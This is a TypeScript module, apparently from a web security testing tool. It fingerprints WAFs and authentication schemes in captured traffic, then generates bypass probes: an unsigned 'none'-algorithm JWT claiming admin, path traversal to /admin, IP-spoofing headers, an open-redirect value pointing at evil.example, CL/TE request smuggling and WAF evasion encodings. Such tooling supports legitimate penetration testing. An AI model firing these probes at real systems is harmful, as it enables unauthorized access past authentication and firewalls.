import type { ComposeRequest, Headers, Transaction } from './model'
import { bypassVariants, type BypassVariant } from './bypass'

export type AuthModule =
    | 'auth::jwt'
    | 'auth::oauth2_oidc'
    | 'auth::saml'
    | 'auth::wsfed'
    | 'auth::cas'
    | 'auth::chain'
    | 'auth::common'

export type SecurityModule = AuthModule | 'security::bypass403' | 'security::waf'

const header = (headers: Headers, name: string): string | undefined =>
    Object.entries(headers).find(([k]) => k.toLowerCase() === name.toLowerCase())?.[1]

const allHeaders = (t: Transaction): Headers => ({
    ...(t.requestHeaders ?? {}),
    ...(t.responseHeaders ?? {})
})

/** One passive WAF fingerprint signal. */
export interface WafSignal {
    vendor: 'cloudflare' | 'aws' | 'akamai' | 'azure' | 'sucuri' | 'f5' | 'imperva'
    confidence: 'high' | 'medium' | 'low'
    evidence: string[]
}

/** WAF record attached to a transaction. */
export interface WafRecord {
    vendor: WafSignal['vendor']
    confidence: WafSignal['confidence']
    evidence: string[]
    probe: 'passive' | 'active'
    /** OOB interaction id this probe is tied to, when a callback confirms the bypass. */
    oobInteractionId?: string
}

const wafSignatures: Record<
    string,
    (h: Headers, body: string, server: string | undefined) => string[]
> = {
    cloudflare: (h, _b, server) => {
        const ev: string[] = []
        if (h['cf-ray']) ev.push(`header cf-ray: ${h['cf-ray']}`)
        if (server?.includes('cloudflare')) ev.push(`server: ${server}`)
        return ev
    },
    aws: (h, _b, _server) => {
        const ev: string[] = []
        for (const [k, v] of Object.entries(h)) {
            if (/awselb|x-amzn-waf|x-amzn-requestid/i.test(k)) ev.push(`header ${k}: ${v}`)
        }
        return ev
    },
    akamai: (h, _b, server) => {
        const ev: string[] = []
        for (const [k] of Object.entries(h)) {
            if (/^akamai-|x-akamai-/i.test(k)) ev.push(`header ${k}`)
        }
        if (server?.includes('AkamaiGHost')) ev.push(`server: ${server}`)
        return ev
    },
    azure: (h, _b, server) => {
        const ev: string[] = []
        for (const [k] of Object.entries(h)) {
            if (/x-azure-ref|x-azure-/i.test(k)) ev.push(`header ${k}: ${h[k]}`)
        }
        if (server?.includes('Microsoft-HTTPAPI')) ev.push(`server: ${server}`)
        return ev
    },
    sucuri: (h, _b, server) => {
        const ev: string[] = []
        if (h['x-sucuri']) ev.push(`header x-sucuri: ${h['x-sucuri']}`)
        if (server?.includes('Sucuri/Cloudproxy')) ev.push(`server: ${server}`)
        return ev
    },
    f5: (h, _b, server) => {
        const ev: string[] = []
        for (const [k, v] of Object.entries(h)) {
            if (/via/i.test(k) && /f5|big-ip/i.test(v)) ev.push(`header ${k}: ${v}`)
            if (/^server$/i.test(k) && /bigip/i.test(v)) ev.push(`header ${k}: ${v}`)
        }
        return ev
    },
    imperva: (h, _b, _server) => {
        const ev: string[] = []
        for (const [k] of Object.entries(h)) {
            if (/x-imperva|incapsula/i.test(k)) ev.push(`header ${k}`)
        }
        return ev
    }
}

const wafVendors = ['cloudflare', 'aws', 'akamai', 'azure', 'sucuri', 'f5', 'imperva'] as const

/** Detect which WAF vendors apply to a captured transaction (passive fingerprinting only). */
export function detectWaf(t: Transaction): WafSignal[] {
    const h = allHeaders(t)
    const body = `${t.requestBody ?? ''}\n${t.responseBody ?? ''}`
    const server = h['server']
    const signals: WafSignal[] = []
    for (const vendor of wafVendors) {
        const evidence = wafSignatures[vendor](h, body, server)
        if (evidence.length) {
            signals.push({
                vendor,
                confidence: evidence.length >= 2 ? 'high' : 'medium',
                evidence
            })
        }
    }
    return signals
}

/** All security modules that apply to one captured transaction. */
export function detectSecurityModules(t: Transaction): SecurityModule[] {
    const modules: SecurityModule[] = []
    for (const m of detectAuthModules(t)) modules.push(m)
    if (t.status === 401 || t.status === 403) modules.push('security::bypass403')
    for (const w of detectWaf(t)) modules.push('security::waf')
    return modules
}

const jwtRe = /eyJ[\w-]+\.[\w-]+\.[\w-]*/
const contains = (re: RegExp, ...values: (string | undefined)[]) =>
    values.some((value) => value !== undefined && re.test(value))

/** Detect which authentication modules apply to a captured transaction. */
export function detectAuthModules(t: Transaction): AuthModule[] {
    const modules: AuthModule[] = []
    const all = { ...(t.requestHeaders ?? {}), ...(t.responseHeaders ?? {}) }
    const authz = header(all, 'authorization') ?? ''
    const wwwAuth = header(all, 'www-authenticate') ?? ''
    const cookie = header(all, 'cookie') ?? header(all, 'set-cookie') ?? ''
    const location = header(all, 'location') ?? ''
    const body = `${t.requestBody ?? ''}\n${t.responseBody ?? ''}`
    const url = t.url?.toLowerCase() ?? ''

    const jwtLike = contains(jwtRe, authz, cookie)
    const bearer = /^bearer\s/i.test(authz)
    const basic = /^basic\s/i.test(authz)

    if (jwtLike) modules.push('auth::jwt')
    if (bearer && !jwtLike) modules.push('auth::oauth2_oidc')
    if (
        !modules.includes('auth::oauth2_oidc') &&
        (/access_token|openid-configuration/i.test(body) ||
            /bearer/i.test(wwwAuth) ||
            /oauth/i.test(location))
    )
        modules.push('auth::oauth2_oidc')
    if (/SAMLRequest|SAMLResponse|urn:oasis:names:tc:SAML:2.0:/i.test(body))
        modules.push('auth::saml')
    if (/wa=|wresult|wsfed|WS-Federation/i.test(body) || /wsfed/i.test(url))
        modules.push('auth::wsfed')
    if (/[?&]ticket=/.test(url) || /cas/i.test(url)) modules.push('auth::cas')
    const signals = [bearer, basic, !!wwwAuth, /cookie/i.test(Object.keys(all).join(','))].filter(
        Boolean
    ).length
    if (signals >= 2) modules.push('auth::chain')
    modules.push('auth::common')
    return modules
}

/** Same request with a new raw path, keeping its query string. */
function withPath(request: ComposeRequest, path: string): ComposeRequest {
    const url = new URL(request.url)
    const q = path.indexOf('?')
    if (q >= 0) {
        url.pathname = path.slice(0, q)
        url.search = path.slice(q)
    } else {
        url.pathname = path
    }
    return { ...request, url: url.toString() }
}

/** Same request with one header replaced (or added). */
function withHeader(request: ComposeRequest, name: string, value: string): ComposeRequest {
    const headers = Object.fromEntries(
        Object.entries(request.headers).filter(([key]) => key.toLowerCase() !== name.toLowerCase())
    )
    return { ...request, headers: { ...headers, [name]: value } }
}

/** Same request without the named header. */
function withoutHeader(request: ComposeRequest, name: string): ComposeRequest {
    const headers = Object.fromEntries(
        Object.entries(request.headers).filter(([key]) => key.toLowerCase() !== name.toLowerCase())
    )
    return { ...request, headers }
}

/** One fuzz probe per supported security module; `auth::common` is always present. */
export function securityVariants(request: ComposeRequest, module: SecurityModule): BypassVariant[] {
    const variants: BypassVariant[] = []
    const push = (label: string, req: ComposeRequest) => variants.push({ label, request: req })

    /** Cross-cutting probes that apply to every authenticated request. */
    const shared: [string, ComposeRequest][] = [
        ['Strip Authorization', withoutHeader(request, 'authorization')],
        ['X-Forwarded-For spoof', withHeader(request, 'x-forwarded-for', '127.0.0.1')],
        ['X-Original-URL override', withHeader(request, 'x-original-url', request.url)],
        ['Method swap', { ...request, method: request.method === 'GET' ? 'POST' : 'GET' }]
    ]
    for (const [label, req] of shared) push(label, req)

    const base = new URL(request.url).pathname
    const session = `session=${encodeURIComponent(request.url)}`
    if (module === 'auth::jwt') {
        push(
            'JWT: none algorithm',
            withHeader(
                request,
                'authorization',
                'Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9.'
            )
        )
        push('JWT: path traversal', withPath(request, `/${base.replace(/^\/+/, '')}/..%2fadmin`))
    } else if (module === 'auth::oauth2_oidc') {
        push('OAuth: introspection bypass', withHeader(request, 'authorization', 'Bearer invalid'))
        push('OAuth: redirect URI', withPath(request, `${base}?redirect_uri=https://evil.example`))
    } else if (module === 'auth::saml') {
        push('SAML: force consumer URL', withHeader(request, 'content-type', 'application/saml'))
        push(
            'SAML: replay request',
            withPath(request, `${base}?SAMLRequest=${encodeURIComponent(session)}`)
        )
    } else if (module === 'auth::wsfed') {
        push('WS-Fed: sign-in wa', withPath(request, `${base}?wa=wsignin1.0`))
        push('WS-Fed: wherereferrer', withHeader(request, 'referer', request.url))
    } else if (module === 'auth::cas') {
        push('CAS: service ticket', withPath(request, `${base}?ticket=ST-fake`))
        push('CAS: renew', withPath(request, `${base}?ticket=ST-fake&renew=true`))
    } else if (module === 'auth::chain') {
        push('Chain: drop secondary auth', withoutHeader(request, 'authorization'))
        push('Chain: clear cookies', withHeader(request, 'cookie', ''))
    } else if (module === 'security::bypass403') {
        for (const variant of bypassVariants(request)) push(variant.label, variant.request)
    } else if (module === 'security::waf') {
        for (const [label, req] of wafVariants(request)) push(label, req)
    }
    // auth::common and unknown modules: only the shared cross-cutting probes above.
    return variants
}

/** Padded junk appended to a body or query param for WAF padding probes. */
const PADDING = 'A'.repeat(4096)

function padBody(request: ComposeRequest): ComposeRequest {
    const body = request.body ? `${request.body}\n${PADDING}` : PADDING
    return { ...request, body }
}

function padParam(request: ComposeRequest): ComposeRequest {
    const url = new URL(request.url)
    url.searchParams.set('x_waf_pad', PADDING)
    return { ...request, url: url.toString() }
}

function hdrXff(request: ComposeRequest): ComposeRequest {
    return withHeader(request, 'x-forwarded-for', '127.0.0.1')
}

function hdrDupe(request: ComposeRequest): ComposeRequest {
    let req = withHeader(request, 'x-original-url', request.url)
    req = withHeader(req, 'x-rewrite-url', request.url)
    return req
}

function ctSwitch(request: ComposeRequest): ComposeRequest {
    const headers: Headers = {}
    let set = false
    for (const [name, value] of Object.entries(request.headers)) {
        if (name.toLowerCase() === 'content-type') {
            headers[name] =
                request.body && request.body.trim()
                    ? 'application/x-www-form-urlencoded'
                    : 'text/plain'
            set = true
        } else headers[name] = value
    }
    if (!set) headers['content-type'] = 'text/plain'
    return { ...request, headers }
}

function chunked(request: ComposeRequest): ComposeRequest {
    return withHeader(request, 'transfer-encoding', 'chunked')
}

function smuggleClte(request: ComposeRequest): ComposeRequest {
    let req = withHeader(request, 'content-length', '0')
    req = withHeader(req, 'transfer-encoding', 'chunked')
    return req
}

function parseJson(request: ComposeRequest): ComposeRequest {
    return withHeader(request, 'content-type', 'application/json')
}

function parseMultipart(request: ComposeRequest): ComposeRequest {
    return withHeader(request, 'content-type', 'multipart/form-data; boundary=----WafBoundary----')
}

function parseXml(request: ComposeRequest): ComposeRequest {
    return withHeader(request, 'content-type', 'application/xml')
}

function encodeDouble(request: ComposeRequest): ComposeRequest {
    try {
        const url = new URL(request.url)
        for (const [name, value] of url.searchParams.entries()) {
            url.searchParams.set(name, encodeURIComponent(encodeURIComponent(value)))
        }
        return { ...request, url: url.toString() }
    } catch {
        return request
    }
}

function encodeUnicode(request: ComposeRequest): ComposeRequest {
    try {
        const url = new URL(request.url)
        const segs = url.pathname.split('/').map((s) =>
            s
                ? Array.from(s)
                      .map((c) => `&#${c.charCodeAt(0)};`)
                      .join('')
                : s
        )
        url.pathname = segs.join('/')
        return { ...request, url: url.toString() }
    } catch {
        return request
    }
}

function protoDowngrade(request: ComposeRequest): ComposeRequest {
    const url = request.url.replace(/^https:/i, 'http:')
    return url === request.url ? request : { ...request, url }
}

const WAF_TECHNIQUES: [string, (request: ComposeRequest) => ComposeRequest][] = [
    ['WAF: pad body', padBody],
    ['WAF: pad param', padParam],
    ['WAF: X-Forwarded-For', hdrXff],
    ['WAF: duplicate headers', hdrDupe],
    ['WAF: switch content-type', ctSwitch],
    ['WAF: chunked transfer-encoding', chunked],
    ['WAF: smuggle CL/TE', smuggleClte],
    ['WAF: force JSON parse', parseJson],
    ['WAF: force multipart parse', parseMultipart],
    ['WAF: force XML parse', parseXml],
    ['WAF: double-encode query', encodeDouble],
    ['WAF: unicode-escape path', encodeUnicode],
    ['WAF: downgrade https to http', protoDowngrade]
]

/** One passive+active WAF bypass probe per technique. */
export function wafVariants(request: ComposeRequest): [string, ComposeRequest][] {
    return WAF_TECHNIQUES.map(([label, apply]) => [label, apply(request)])
}
